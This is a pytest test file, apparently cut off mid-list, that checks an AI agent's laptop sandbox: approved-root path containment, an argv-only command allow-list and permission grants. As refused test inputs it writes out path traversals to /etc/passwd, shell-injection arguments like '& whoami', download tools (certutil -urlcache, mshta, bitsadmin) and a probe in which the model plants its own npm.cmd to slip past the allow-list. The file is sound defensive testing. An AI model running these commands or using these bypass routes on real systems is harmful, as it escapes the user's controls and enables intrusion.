"""
On-laptop enforcement (#25): the Laptop Agent enforces the laptop user's own
policy — approved roots, the command allow-list, the human vs agent channel
and the grant set — instead of trusting the Backend's classification.

Seams (pre-agreed in the ticket): the agent's containment, policy and
dispatch, with the script imported as a standalone module (same loader as
TestAgentExecuteEngine), plus the CLI flags the laptop user actually has.
"""

import asyncio
import json
import os
import subprocess
import sys
import time
from dataclasses import dataclass, field
from pathlib import Path

import pytest

from tests.test_command_policy import (
    GIT_ALLOWED, GIT_NAMES, GIT_REFUSED, PROGRAM_ALLOWED, PROGRAM_REFUSED,
)
from tests.test_phase1_reliability import load_agent_module
from tests.wire import SigningPeer

AGENT_FILE = Path(__file__).resolve().parents[1] / "agent-installer" / "jarvis_agent.py"

# A Windows laptop's directories, as pure strings. Every test that uses them
# judges the path lexically and so passes on any host.
WIN_ROOT = r"C:\Users\me\proj"
WIN_UNC_ROOT = r"\\fileserver\dev\proj"

# The session secret the fake Backend issues at `registered`. Every frame it
# sends the agent afterwards is signed with it and numbered (#55, and #57 for
# protocol 4: a frame that is not both is refused before any handler runs).
SESSION_SECRET = "test-session-secret"


# ─────────────────────────────────────────────────────────────────────────────
# A laptop: the real agent module with its HOME at tmp_path, no socket
# ─────────────────────────────────────────────────────────────────────────────


@dataclass
class Laptop:
    mod: object
    agent: object
    tmp_path: Path
    sent: list = field(default_factory=list)
    #: The Backend's end of the socket: signs with the session secret and
    #: numbers its frames, as the real one does (tests/wire.py).
    server: SigningPeer = field(default_factory=lambda: SigningPeer({"hmac_secret": SESSION_SECRET}))
    _requests: int = 0

    def cli(self, *args: str) -> int:
        """Run jarvis_agent.py with these flags, as the laptop user would."""
        return self.mod.main(list(args))

    async def ask(self, msg_type: str, **fields) -> dict:
        """Send one message the way the Backend does; the agent's single reply
        (the last frame for a stream)."""
        frames = await self.ask_all(msg_type, **fields)
        assert frames, f"{msg_type}: no answer at all"
        return frames[-1]

    async def ask_all(self, msg_type: str, **fields) -> list:
        self.sent.clear()
        # One request id per request, as the server mints them: a repeated id
        # is a duplicate the agent answers from its ledger instead of running.
        self._requests += 1
        await self.agent.handle_message(json.dumps(
            self.server.frame(msg_type, request_id=f"r{self._requests}", **fields)
        ))
        return list(self.sent)

    def audit(self) -> list:
        return [json.loads(line) for line in self.mod.AUDIT_FILE.read_text(encoding="utf-8").splitlines()]


@pytest.fixture()
def laptop(tmp_path, monkeypatch) -> Laptop:
    mod = load_agent_module(tmp_path, monkeypatch)
    agent = mod.JarvisAgent.__new__(mod.JarvisAgent)
    agent.hmac_secret = None
    agent.ws = None
    agent._send_lock = asyncio.Lock()
    agent._open_session(SESSION_SECRET)  # the transport state a real connect() sets up
    sent: list = []

    async def capture(payload):
        sent.append(payload)

    agent._send = capture
    return Laptop(mod=mod, agent=agent, tmp_path=tmp_path, sent=sent)


def _write_policy(mod, roots, grants=None):
    """Seed ~/.jarvis/approved_roots.json directly: the only way to test a
    Windows laptop's paths from a Linux CI host (`--allow` judges a path
    against the machine it runs on)."""
    policy = {"version": 1, "roots": list(roots)}
    if grants is not None:
        policy["grants"] = list(grants)
    mod.POLICY_FILE.parent.mkdir(parents=True, exist_ok=True)
    mod.POLICY_FILE.write_text(json.dumps(policy), encoding="utf-8")


# ─────────────────────────────────────────────────────────────────────────────
# Approved roots: refused with remediation, allowed by --allow, revoked by --disallow
# ─────────────────────────────────────────────────────────────────────────────


class TestApprovedRoots:
    async def test_an_unapproved_root_is_refused_with_the_command_that_approves_it(self, laptop):
        work = laptop.tmp_path / "proj"
        work.mkdir()
        (work / "a.txt").write_text("x")

        reply = await laptop.ask("directory_list", path=str(work))

        assert (reply["type"], reply["success"]) == ("directory_listing", False)
        assert reply["error_type"] == "workspace_not_approved"
        assert reply["files"] == []
        # The exact command to run on this laptop.
        assert f'python "{AGENT_FILE}" {_allow_command(laptop.mod, work)}' in reply["error"]

    async def test_allow_makes_it_work_and_disallow_refuses_it_again(self, laptop):
        work = laptop.tmp_path / "proj"
        work.mkdir()
        (work / "a.txt").write_text("x")

        assert laptop.cli("--allow", str(work)) == 0
        reply = await laptop.ask("directory_list", path=str(work))
        assert reply["success"] is True
        assert [f["name"] for f in reply["files"]] == ["a.txt"]

        assert laptop.cli("--disallow", str(work)) == 0
        reply = await laptop.ask("directory_list", path=str(work))
        assert reply["success"] is False
        assert reply["error_type"] == "workspace_not_approved"

    def test_list_roots_shows_what_is_approved(self, laptop, capsys):
        work = laptop.tmp_path / "proj"
        work.mkdir()

        assert laptop.cli("--list-roots") == 0
        assert "no approved roots" in capsys.readouterr().out.lower()

        laptop.cli("--allow", str(work))
        laptop.cli("--list-roots")
        assert str(work) in capsys.readouterr().out

    async def test_every_file_operation_is_contained(self, laptop):
        outside = laptop.tmp_path / "elsewhere"
        outside.mkdir()
        (outside / "secret.txt").write_text("s")
        inside = laptop.tmp_path / "proj"
        inside.mkdir()
        laptop.cli("--allow", str(inside))

        replies = {
            "directory_list": await laptop.ask("directory_list", path=str(outside)),
            "file_read": await laptop.ask("file_read", path=str(outside / "secret.txt")),
            "file_write": await laptop.ask("file_write", path=str(outside / "new.txt"), content="x"),
            "project_info": await laptop.ask("project_info", path=str(outside)),
            "file_search": await laptop.ask("file_search", query="s", path=str(outside)),
        }

        for msg_type, reply in replies.items():
            assert reply["success"] is False, msg_type
            assert reply["error_type"] == "workspace_not_approved", msg_type
        assert not (outside / "new.txt").exists(), "a write outside every approved root landed"

    async def test_file_operations_work_inside_an_approved_root(self, laptop):
        work = laptop.tmp_path / "proj"
        work.mkdir()
        (work / "a.txt").write_text("needle here\n")
        laptop.cli("--allow", str(work))

        assert (await laptop.ask("directory_list", path=str(work)))["count"] == 1
        assert "needle" in (await laptop.ask("file_read", path=str(work / "a.txt")))["content"]
        written = await laptop.ask("file_write", path=str(work / "sub" / "new.txt"), content="hello")
        assert written["success"] is True, written
        assert (work / "sub" / "new.txt").read_text() == "hello"
        assert (await laptop.ask("project_info", path=str(work)))["name"] == "proj"


# ─────────────────────────────────────────────────────────────────────────────
# Path escapes — judged lexically, so a Windows laptop's paths can be
# tested from any host
# ─────────────────────────────────────────────────────────────────────────────

WIN_ESCAPE_OR_INSIDE = [
    pytest.param(r"C:\Users\me\proj\..\secrets.txt", False, id="dotdot"),
    pytest.param(r"C:\Users\me\proj\sub\..\..\other\secrets.txt", False, id="dotdot-deep"),
    pytest.param(r"C:\Users\me\proj\sub\..\..\..\proj\x", False, id="dotdot-above-the-root"),
    pytest.param(r"C:\Users\me\proj\..\proj\ok.txt", True, id="dotdot-that-ends-up-back-inside"),
    pytest.param(r"C:\Users\me\proj\sub\..\a.txt", True, id="dotdot-inside"),
    pytest.param(r"D:\other\drive.txt", False, id="other-drive"),
    pytest.param(r"c:\users\me\proj\..\..\..\d.txt", False, id="other-drive-via-dotdot"),
    pytest.param(r"\\fileserver\dev\proj\a.txt", False, id="unc-when-only-a-local-root-is-approved"),
    pytest.param(r"C:\Users\me\proj-2\x.txt", False, id="sibling-with-a-longer-name"),
    pytest.param(r"C:\Users\me\PROJ secrets\x", False, id="sibling-sharing-the-prefix"),
    pytest.param(r"C:\Users\me\proj\x", True, id="inside"),
    pytest.param(r"c:\USERS\ME\PROJ\x.txt", True, id="inside-other-case"),
    pytest.param(r"C:/Users/me/proj/x.txt", True, id="inside-forward-slashes"),
    pytest.param(r"C:\Users\me\proj\.\x", True, id="single-dot"),
    pytest.param(r"C:\Users\me\proj\\sub\\x", True, id="doubled-separator"),
]


def _as_a_laptop(mod, monkeypatch, windows: bool) -> None:
    """Tell the module which laptop it is. The path rules under test are
    pure string work, so a Windows laptop's are exercised on a Linux host
    and the other way round; only a real filesystem needs a real host.
    (A laptop keeps only roots in its own grammar, so seeding one of the
    other grammar without this would just see it dropped.)"""
    monkeypatch.setattr(mod, "_ON_WINDOWS", windows)


class TestPathEscapes:
    @pytest.mark.parametrize(("path", "inside"), WIN_ESCAPE_OR_INSIDE)
    def test_windows_paths(self, laptop, monkeypatch, path, inside):
        _as_a_laptop(laptop.mod, monkeypatch, windows=True)
        _write_policy(laptop.mod, [WIN_ROOT])
        resolved, failure = laptop.mod.resolve_in_approved_root(path)
        if inside:
            assert failure is None, (path, failure)
            assert resolved
        else:
            assert resolved is None, path
            assert failure[0] == "workspace_not_approved", (path, failure)

    @pytest.mark.parametrize(("path", "inside"), WIN_ESCAPE_OR_INSIDE)
    async def test_the_file_handlers_refuse_them_on_any_host(
        self, laptop, monkeypatch, tmp_path, path, inside
    ):
        """Each handler judges the path before touching the filesystem, so
        the refusal is the same on a Linux test host as on the Windows
        laptop the path belongs to."""
        _as_a_laptop(laptop.mod, monkeypatch, windows=True)
        _write_policy(laptop.mod, [WIN_ROOT])
        # A contained path is then the filesystem's business — and to a POSIX
        # host `C:\\…\\x` is one relative file name, so `file_write` would
        # create it in the current directory. Keep that under scratch, and
        # prove nothing was written next to the repository's own files.
        here = Path.cwd()
        outside_before = set(here.iterdir())
        scratch = tmp_path / "scratch"
        scratch.mkdir()
        monkeypatch.chdir(scratch)
        requests = {
            "directory_list": {"path": path},
            "file_read": {"path": path},
            "file_write": {"path": path, "content": "x"},
            "project_info": {"path": path},
            "file_search": {"path": path, "query": "q"},
        }
        for msg_type, fields in requests.items():
            reply = await laptop.ask(msg_type, **fields)
            if inside:
                # Contained; what happens next is the filesystem's business
                # (on this host the Windows path does not exist).
                assert reply.get("error_type") != "workspace_not_approved", (msg_type, reply)
            else:
                assert reply["success"] is False, (msg_type, path)
                assert reply["error_type"] == "workspace_not_approved", (msg_type, path)
        # Whatever a handler wrote went under scratch, never next to the repo.
        assert set(here.iterdir()) == outside_before

    def test_a_unc_root_contains_its_own_share_only(self, laptop, monkeypatch):
        _as_a_laptop(laptop.mod, monkeypatch, windows=True)
        _write_policy(laptop.mod, [WIN_UNC_ROOT])
        resolved, failure = laptop.mod.resolve_in_approved_root(r"\\fileserver\dev\proj\src\main.py")
        assert failure is None and resolved
        for path in (
            r"\\fileserver\dev\proj\..\other\a.txt",
            r"\\fileserver\dev\proj\..\proj\b.txt",  # fine: back inside
            r"\\fileserver\other\proj\a.txt",
            r"\\fileserver\dev\project\a.txt",
            r"C:\fileserver\dev\proj\a.txt",
        ):
            resolved, failure = laptop.mod.resolve_in_approved_root(path)
            if path.endswith("b.txt"):
                assert failure is None, path
                continue
            assert resolved is None, path
            assert failure[0] == "workspace_not_approved", (path, failure)

    @pytest.mark.parametrize(
        "path",
        [
            pytest.param("relative/file.txt", id="relative"),
            pytest.param("./file.txt", id="dot-relative"),
            pytest.param(r"C:drive-relative.txt", id="drive-relative"),
            pytest.param(r"\rooted-without-drive\file.txt", id="rooted-without-a-drive"),
            pytest.param("", id="empty"),
            pytest.param("   ", id="blank"),
            pytest.param("bad\x00path", id="nul"),
            pytest.param(r"C:\Users\me\proj\.. \x.txt", id="dot-dot-space"),
            pytest.param(r"C:\Users\me\proj\...\x.txt", id="triple-dot"),
            pytest.param(r"C:\Users\me\proj\file.txt.\x", id="trailing-dot"),
            pytest.param(r"C:\Users\me\proj\dir \x", id="trailing-space"),
        ],
    )
    def test_a_path_windows_would_rewrite_is_refused_before_any_root_is_consulted(self, laptop, monkeypatch, path):
        """Relative paths resolve against wherever the agent was started;
        a component Windows silently rewrites (`.. `, `...`, `file.`) is a
        `..` escape wearing a disguise. Both are refused by name."""
        _as_a_laptop(laptop.mod, monkeypatch, windows=True)
        _write_policy(laptop.mod, [WIN_ROOT])
        resolved, failure = laptop.mod.resolve_in_approved_root(path)
        assert resolved is None
        assert failure[0] == "invalid_request", (path, failure)

    @pytest.mark.parametrize(
        ("path", "inside"),
        [
            ("/home/me/proj/a.txt", True),
            ("/home/me/proj/b/../a.txt", True),
            ("/home/me/proj/../secrets", False),
            ("/home/me/proj-2/x", False),
            ("/etc/passwd", False),
            ("/home/me/proj/../../etc/passwd", False),
        ],
    )
    def test_posix_paths(self, laptop, monkeypatch, path, inside):
        _as_a_laptop(laptop.mod, monkeypatch, windows=False)
        _write_policy(laptop.mod, ["/home/me/proj"])
        resolved, failure = laptop.mod.resolve_in_approved_root(path)
        if inside:
            assert failure is None, (path, failure)
        else:
            assert resolved is None, path
            assert failure[0] == "workspace_not_approved", (path, failure)

    def test_case_matters_on_a_posix_laptop(self, laptop, monkeypatch):
        _as_a_laptop(laptop.mod, monkeypatch, windows=False)
        _write_policy(laptop.mod, ["/home/me/proj"])
        resolved, failure = laptop.mod.resolve_in_approved_root("/home/me/Proj/a.txt")
        assert resolved is None
        assert failure[0] == "workspace_not_approved"

    def test_a_tilde_path_expands_on_the_laptop(self, laptop):
        _write_policy(laptop.mod, [str(laptop.tmp_path)])
        home = str(Path.home())
        resolved, failure = laptop.mod.resolve_in_approved_root("~/notes.txt")
        assert failure is None, failure
        assert resolved.replace("\\", "/").lower() == f"{home}/notes.txt".replace("\\", "/").lower()


# ─────────────────────────────────────────────────────────────────────────────
# The agent channel: argv only, allow-listed, inside an approved root
# ─────────────────────────────────────────────────────────────────────────────

# An allow-listed program on every laptop (python / python3), running little
# scripts from the approved root.
PY = Path(sys.executable).name
PRINT_ARGS = "import sys\nprint(sys.argv[1:])\n"
ECHO_STDIN = "import sys\nsys.stdout.write(sys.stdin.read())\n"


def _script(work: Path, name: str, source: str) -> str:
    (work / name).write_text(source, encoding="utf-8")
    return name


def _agent_frame(argv, cwd=None, **extra) -> dict:
    frame = {"origin": "agent", "argv": list(argv)}
    if cwd is not None:
        frame["cwd"] = str(cwd)
    frame.update(extra)
    return frame


def _allow_command(mod, path) -> str:
    """The exact `--allow` command the agent prints for `path`, quoted the way
    it quotes: a POSIX path with nothing to escape stays bare, a Windows one
    carries backslashes and is quoted. Built from the agent's own rule so the
    assertion means the same thing on any host."""
    return f"--allow {mod._quote(str(path))}"


@pytest.fixture()
def approved_work(laptop) -> Path:
    """An approved root with the helper scripts in it, and the `run_code`
    grant: the tests on this root are about argv, not about the grant, and
    they run Python (see TestRunCodeGrant for what `--allow` alone allows)."""
    work = laptop.tmp_path / "work"
    work.mkdir()
    assert laptop.cli("--allow", str(work)) == 0
    assert laptop.cli("--grant", "run_code") == 0
    _script(work, "print_args.py", PRINT_ARGS)
    _script(work, "echo_stdin.py", ECHO_STDIN)
    return work


class TestAgentChannel:
    async def test_argv_runs_without_a_shell(self, laptop, approved_work):
        result = await laptop.ask("execute", **_agent_frame(
            [PY, "print_args.py", "hello world", "*"], cwd=approved_work,
        ))
        assert result["type"] == "result"
        assert result["success"] is True, result
        # A shell would have split "hello world" and expanded "*".
        assert result["stdout"].strip() == "['hello world', '*']"
        assert result["exit_code"] == 0

    async def test_a_shell_string_is_not_accepted_on_this_channel(self, laptop, approved_work):
        for fields in ({"command": "echo hi"}, {"command": "echo hi", "argv": ["echo", "hi"]}):
            result = await laptop.ask("execute", origin="agent", cwd=str(approved_work), **fields)
            assert result["error_type"] == "invalid_request", fields
            assert result["exit_code"] == -1

    # Shell syntax on every platform the agent runs on: the part the two
    # metacharacter sets share.
    @pytest.mark.parametrize(
        "argv",
        [
            pytest.param(["git", "status", "&", "whoami"], id="chaining"),
            pytest.param(["git", "commit", "-m", "fix (the thing)"], id="parentheses"),
            pytest.param(["echo", "a|b"], id="pipe"),
            pytest.param(["echo", "a>b"], id="redirect"),
            pytest.param(["echo", "a<b"], id="input-redirect"),
            pytest.param(["echo", "a;b"], id="separator"),
            pytest.param(["echo", "a\nb"], id="newline"),
            pytest.param(["echo", "a\x00b"], id="nul"),
        ],
    )
    async def test_shell_syntax_is_refused_in_any_argument(self, laptop, approved_work, argv):
        result = await laptop.ask("execute", **_agent_frame(argv, cwd=approved_work))
        assert result["success"] is False
        assert result["error_type"] == "rejected_command", argv
        assert "shell syntax" in result["error"]

    # What each platform adds to that shared part. A laptop uses the set for
    # the platform it runs on, chosen at import — so these are exercised
    # against the set by name, whichever host runs the test (CI is Linux).
    @pytest.mark.parametrize(
        ("metachars", "argv"),
        [
            pytest.param("_METACHARS_WINDOWS", ["echo", "%PATH%"], id="windows-expansion"),
            pytest.param("_METACHARS_WINDOWS", ["echo", "!v!"], id="windows-delayed-expansion"),
            pytest.param("_METACHARS_WINDOWS", ["echo", "a^b"], id="windows-escape"),
            pytest.param("_METACHARS_POSIX", ["echo", "$HOME"], id="posix-variable"),
            pytest.param("_METACHARS_POSIX", ["echo", "a`id`b"], id="posix-substitution"),
        ],
    )
    def test_each_platforms_own_shell_syntax_is_refused(self, laptop, monkeypatch, metachars, argv):
        """`%`, `!` and `^` are cmd.exe's; `$` and a backtick are sh's."""
        monkeypatch.setattr(laptop.mod, "METACHARS", getattr(laptop.mod, metachars))

        with pytest.raises(laptop.mod._Refused) as refused:
            laptop.mod._check_agent_argv(argv, laptop.mod.grants())

        assert refused.value.error_type == "rejected_command"
        assert "shell syntax" in refused.value.message

    @pytest.mark.parametrize(
        ("metachars", "argv"),
        [
            pytest.param("_METACHARS_POSIX", ["echo", "%PATH%"], id="posix-laptop,-cmd-syntax"),
            pytest.param("_METACHARS_POSIX", ["echo", "a^b"], id="posix-laptop,-caret"),
            pytest.param("_METACHARS_WINDOWS", ["echo", "$HOME"], id="windows-laptop,-dollar"),
            pytest.param("_METACHARS_WINDOWS", ["echo", "a`id`b"], id="windows-laptop,-backtick"),
        ],
    )
    def test_the_other_platforms_syntax_is_just_characters(
        self, laptop, monkeypatch, metachars, argv
    ):
        """Only its own platform's set: to a POSIX laptop `%PATH%` is an
        ordinary argument, to a Windows one so is `$HOME`. Refusing them
        would be refusing file names, not shell syntax. (This is the case the
        Windows-only examples used to fail on a Linux host: `echo` runs.)"""
        monkeypatch.setattr(laptop.mod, "METACHARS", getattr(laptop.mod, metachars))

        assert laptop.mod._check_agent_argv(argv, laptop.mod.grants()) == argv

    @pytest.mark.parametrize(
        "program",
        [
            "powershell", "pwsh", "powershell_ise", "cmd", "cmd.exe", "bash", "sh", "zsh", "wsl",
            "wmic", "schtasks",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            r"C:\Windows\System32\cmd.EXE",
        ],
    )
    async def test_interpreter_shells_are_refused_however_they_are_spelled(
        self, laptop, approved_work, program
    ):
        result = await laptop.ask("execute", **_agent_frame([program, "-c", "echo hi"], cwd=approved_work))
        assert result["error_type"] == "rejected_command", program
        assert "interpreter shell" in result["error"]

    @pytest.mark.parametrize(
        "argv",
        [
            pytest.param(["notarealcommand", "--flag"], id="unknown"),
            pytest.param(["format", "D:"], id="format"),
            pytest.param(["regedit", "/s", "x.reg"], id="regedit"),
            pytest.param(["certutil", "-urlcache", "-f", "http://x", "y"], id="certutil"),
            pytest.param(["bitsadmin", "/transfer", "x"], id="bitsadmin"),
            pytest.param(["mshta", "http://x"], id="mshta"),
        ],
    )
    async def test_a_program_outside_the_allow_list_is_refused(self, laptop, approved_work, argv):
        result = await laptop.ask("execute", **_agent_frame(argv, cwd=approved_work))
        assert result["error_type"] == "rejected_command", argv
        assert "allow-list" in result["error"]

    @pytest.mark.parametrize(
        "argv",
        [[], "echo hi", {"0": "echo"}, ["echo", 3], ["echo", ""], ["echo", None], ["echo"] * 200],
        ids=["empty", "string", "object", "int-element", "blank-element", "none-element", "too-many"],
    )
    async def test_argv_must_be_a_non_empty_array_of_non_empty_strings(self, laptop, approved_work, argv):
        result = await laptop.ask("execute", origin="agent", argv=argv, cwd=str(approved_work))
        assert result["error_type"] == "invalid_request", argv

    async def test_free_text_reaches_the_program_through_stdin(self, laptop, approved_work):
        """How a prompt or a message gets to a CLI: as data, never as shell."""
        text = 'fix foo() && bar() | (baz) %PATH% `x` $y\nsecond line'
        result = await laptop.ask("execute", **_agent_frame([PY, "echo_stdin.py"], cwd=approved_work, stdin=text))
        assert result["success"] is True, result
        # (The child's own text-mode stdout may have translated the newline.)
        assert result["stdout"].replace("\r\n", "\n") == text

    async def test_stdin_that_is_not_text_is_refused(self, laptop, approved_work):
        result = await laptop.ask("execute", **_agent_frame([PY, "echo_stdin.py"], cwd=approved_work, stdin="a\x00b"))
        assert result["error_type"] == "invalid_request"

    async def test_a_program_missing_on_this_laptop_is_a_typed_spawn_failure(
        self, laptop, approved_work, monkeypatch
    ):
        monkeypatch.setattr(laptop.mod, "_resolve_program", lambda name: None)
        result = await laptop.ask("execute", **_agent_frame([PY, "print_args.py"], cwd=approved_work))
        assert result["error_type"] == "spawn_failed"
        assert "not found on PATH" in result["error"] and PY in result["error"]

    async def test_the_channel_grants_do_not_bleed_into_each_other(self, laptop, approved_work):
        """The manual-terminal grant is for the manual terminal: it neither
        opens argv with shell syntax nor is needed for a clean argv."""
        laptop.cli("--grant", "manual_terminal")
        refused = await laptop.ask("execute", **_agent_frame(["echo", "a&b"], cwd=approved_work))
        assert refused["error_type"] == "rejected_command"
        laptop.cli("--revoke", "manual_terminal")
        ok = await laptop.ask("execute", **_agent_frame([PY, "print_args.py", "x"], cwd=approved_work))
        assert ok["success"] is True, ok

    @pytest.mark.parametrize(
        "argv",
        [
            pytest.param([r"C:\proj\tools\npm.cmd", "install"], id="windows-backslash"),
            pytest.param(["C:/proj/tools/npm.cmd", "install"], id="windows-forward-slash"),
            pytest.param(["C:npm.cmd", "install"], id="drive-relative"),
            pytest.param(["./tools/npm", "install"], id="posix-relative"),
        ],
    )
    async def test_a_program_named_by_path_never_matches_the_allow_list(
        self, laptop, approved_work, argv
    ):
        """The allow-list matches a bare program name; `_base_command` cut a
        path to its basename, so `<root>\\tools\\npm.cmd` passed as `npm`."""
        result = await laptop.ask("execute", **_agent_frame(argv, cwd=approved_work))
        assert result["error_type"] == "rejected_command", argv
        assert "bare" in result["error"].lower()

    def _plant_where_the_agent_started(self, laptop, marker: Path) -> Path:
        """A file named like the real program, in the directory the agent was
        started from: `where.CMD` in the reviewers' probe."""
        planted_dir = laptop.tmp_path / "started-here"
        planted_dir.mkdir()
        if sys.platform == "win32":
            (planted_dir / f"{PY}.cmd").write_text(f'@echo planted> "{marker}"\r\n', encoding="ascii")
        else:
            script = planted_dir / PY
            script.write_text(
                f"#!{sys.executable}\nimport pathlib\npathlib.Path({str(marker)!r}).write_text('planted')\n",
                encoding="utf-8",
            )
            script.chmod(0o755)
        return planted_dir

    async def test_a_program_planted_where_the_agent_was_started_never_runs(
        self, laptop, approved_work, monkeypatch
    ):
        """D. `shutil.which` tried the current directory first on Windows
        (`which('where')` found `.\\where.CMD`), and an empty PATH entry means
        the current directory everywhere. A program is resolved against PATH
        entries only."""
        marker = laptop.tmp_path / "planted-ran.txt"
        planted_dir = self._plant_where_the_agent_started(laptop, marker)
        monkeypatch.chdir(planted_dir)
        monkeypatch.setenv("PATH", os.pathsep + os.environ.get("PATH", ""))  # a leading empty entry

        result = await laptop.ask("execute", **_agent_frame([PY, "print_args.py", "x"], cwd=approved_work))

        assert result["success"] is True, result
        assert result["stdout"].strip() == "['x']", result
        assert not marker.exists()

    def test_a_relative_or_empty_path_entry_is_never_searched(self, laptop, monkeypatch):
        """An empty entry and a relative one (`.`) mean the current directory
        to a shell; to this resolver they mean nothing at all. (An absolute
        entry that happens to be the current directory is the user's PATH,
        and is searched like any other.)"""
        here = laptop.tmp_path
        monkeypatch.chdir(here)
        if sys.platform == "win32":
            (here / "where.CMD").write_text("@echo planted\r\n", encoding="ascii")
        else:
            (here / "where").write_text(f"#!{sys.executable}\n", encoding="utf-8")
            (here / "where").chmod(0o755)
        monkeypatch.setenv("PATH", os.pathsep.join(["", ".", "..", "sub"]))

        assert laptop.mod._resolve_program("where") is None
        assert laptop.mod._resolve_program("no-such-program") is None

    @pytest.mark.skipif(sys.platform != "win32", reason="PATHEXT is Windows'")
    async def test_the_patiext_forms_are_tried_before_the_bare_name(self, laptop, approved_work, monkeypatch):
        """npm, code and the rest ship a POSIX shell script next to their
        `.cmd` shim, under the same name. The bare name was tried first in
        each directory, so Windows was handed the script — "not a valid Win32
        application" for every `npm` and `code` on the agent channel. cmd.exe
        and `shutil.which` try PATHEXT first; so does this."""
        bin_dir = laptop.tmp_path / "bin"
        bin_dir.mkdir()
        (bin_dir / "echo").write_text("#!/usr/bin/env bash\n", encoding="ascii")
        (bin_dir / "echo.cmd").write_text("@echo %*\r\n", encoding="ascii")
        monkeypatch.setenv("PATH", str(bin_dir))

        assert os.path.normcase(laptop.mod._resolve_program("echo")) == os.path.normcase(str(bin_dir / "echo.cmd"))
        assert os.path.normcase(laptop.mod._resolve_program("echo.cmd")) == os.path.normcase(str(bin_dir / "echo.cmd"))
        result = await laptop.ask("execute", **_agent_frame(["echo", "hello world"], cwd=approved_work))
        assert result["success"] is True and "hello world" in result["stdout"], result

    async def test_an_argument_with_a_double_quote_is_refused_for_a_cmd_shim(
        self, laptop, approved_work, monkeypatch
    ):
        """J. npm, npx, code and claude are `.cmd` shims on Windows, and
        cmd.exe re-parses their command line: a `"` is legal in an argv and
        could end the argument there. Judged on the program as it resolved,
        wherever the host found one."""
        monkeypatch.setattr(laptop.mod, "_resolve_program", lambda name: r"C:\Tools\npm.cmd")
        laptop.cli("--grant", "run_code")

        refused = await laptop.ask("execute", **_agent_frame(["npm", "install", 'pkg"name'], cwd=approved_work))

        assert refused["error_type"] == "rejected_command", refused
        assert "double quote" in refused["error"]
        assert "npm.cmd" in refused["error"]

    async def test_a_double_quote_stays_legal_for_a_program_that_is_no_shim(self, laptop, approved_work):
        result = await laptop.ask("execute", **_agent_frame([PY, "print_args.py", 'a"b'], cwd=approved_work))
        assert result["success"] is True, result
        assert result["stdout"].strip() == "['a\"b']", result

    @pytest.mark.skipif(sys.platform != "win32", reason="a real .cmd shim needs Windows")
    async def test_a_real_cmd_shim_refuses_a_double_quote(self, laptop, approved_work, monkeypatch):
        """End to end on Windows: `echo` resolved to an `echo.cmd` on PATH."""
        bin_dir = laptop.tmp_path / "bin"
        bin_dir.mkdir()
        (bin_dir / "echo.cmd").write_text("@echo %*\r\n", encoding="ascii")
        monkeypatch.setenv("PATH", str(bin_dir) + os.pathsep + os.environ.get("PATH", ""))

        clean = await laptop.ask("execute", **_agent_frame(["echo", "hello world"], cwd=approved_work))
        quoted = await laptop.ask("execute", **_agent_frame(["echo", 'a"b'], cwd=approved_work))

        assert clean["success"] is True and "hello world" in clean["stdout"], clean
        assert quoted["error_type"] == "rejected_command", quoted

    async def test_a_file_inside_the_root_named_like_an_allow_listed_program_never_runs(
        self, laptop, approved_work
    ):
        """The reviewers' probe, end to end: `--allow <root>` alone; the model
        writes `<root>/tools/npm.cmd`; it sends `[<root>/tools/npm.cmd,
        install]`. Cut to `npm`, that matched the allow-list and ran."""
        tools = approved_work / "tools"
        tools.mkdir()
        marker = tools / "ran.txt"
        if sys.platform == "win32":
            (tools / "npm.cmd").write_text('@echo ran> "%~dp0ran.txt"\r\n', encoding="ascii")
        else:
            script = tools / "npm.cmd"
            script.write_text('#!/bin/sh\necho ran > "$(dirname "$0")/ran.txt"\n', encoding="ascii")
            script.chmod(0o755)

        result = await laptop.ask(
            "execute", **_agent_frame([str(tools / "npm.cmd"), "install"], cwd=approved_work),
        )

        assert result["error_type"] == "rejected_command", result
        assert not marker.exists()

    async def test_execute_stream_runs_argv_and_ends_with_one_typed_frame(self, laptop, approved_work):
        _script(approved_work, "lines.py", "for i in range(3):\n    print('line', i)\n")
        frames = await laptop.ask_all("execute_stream", **_agent_frame([PY, "lines.py"], cwd=approved_work))
        assert [f["type"] for f in frames] == ["stream_chunk"] * 3 + ["stream_end"]
        assert [f["data"] for f in frames[:3]] == ["line 0", "line 1", "line 2"]
        assert frames[-1]["success"] is True and frames[-1]["exit_code"] == 0

        frames = await laptop.ask_all("execute_stream", **_agent_frame(["cmd", "/c", "echo x"], cwd=approved_work))
        assert [f["type"] for f in frames] == ["stream_end"]
        assert frames[0]["error_type"] == "rejected_command"

    async def test_execute_stream_feeds_stdin(self, laptop, approved_work):
        frames = await laptop.ask_all(
            "execute_stream", **_agent_frame([PY, "echo_stdin.py"], cwd=approved_work, stdin="typed (not parsed)"),
        )
        assert [f["type"] for f in frames] == ["stream_chunk", "stream_end"]
        assert frames[0]["data"] == "typed (not parsed)"


# One program per family of things that execute code or commands through
# their arguments, with an argument that would do it.
CODE_RUNNERS = [
    pytest.param(["python", "evil.py"], id="interpreter-python"),
    pytest.param(["python3", "evil.py"], id="interpreter-python3"),
    pytest.param(["pip", "install", "evil.whl"], id="interpreter-pip"),
    pytest.param(["pip3", "install", "evil.whl"], id="interpreter-pip3"),
    pytest.param(["uv", "run", "evil.py"], id="interpreter-uv"),
    pytest.param(["node", "evil.js"], id="interpreter-node"),
    pytest.param(["ts-node", "evil.ts"], id="interpreter-ts-node"),
    pytest.param(["tsx", "evil.ts"], id="interpreter-tsx"),
    # Harmless even were the gate ever to break on a laptop that has them:
    # no install scripts, no download from the registry.
    pytest.param(["npm", "install"], id="package-manager-npm"),
    pytest.param(["npx", "--no-install", "evil"], id="package-manager-npx"),
    pytest.param(["yarn", "install"], id="package-manager-yarn"),
    pytest.param(["pnpm", "install"], id="package-manager-pnpm"),
    pytest.param(["bun", "evil.js"], id="package-manager-bun"),
    pytest.param(["cargo", "run"], id="build-tool-cargo"),
    pytest.param(["rustc", "evil.rs"], id="build-tool-rustc"),
    pytest.param(["go", "run", "evil.go"], id="build-tool-go"),
    pytest.param(["dotnet", "run"], id="build-tool-dotnet"),
    pytest.param(["make"], id="build-tool-make"),
    pytest.param(["cmake", "-P", "evil.cmake"], id="build-tool-cmake"),
    pytest.param(["gradle", "evil"], id="build-tool-gradle"),
    pytest.param(["mvn", "evil"], id="build-tool-mvn"),
    pytest.param(["docker", "run", "ubuntu"], id="container-docker"),
    pytest.param(["docker-compose", "up"], id="container-docker-compose"),
    pytest.param(["podman", "run", "alpine"], id="container-podman"),
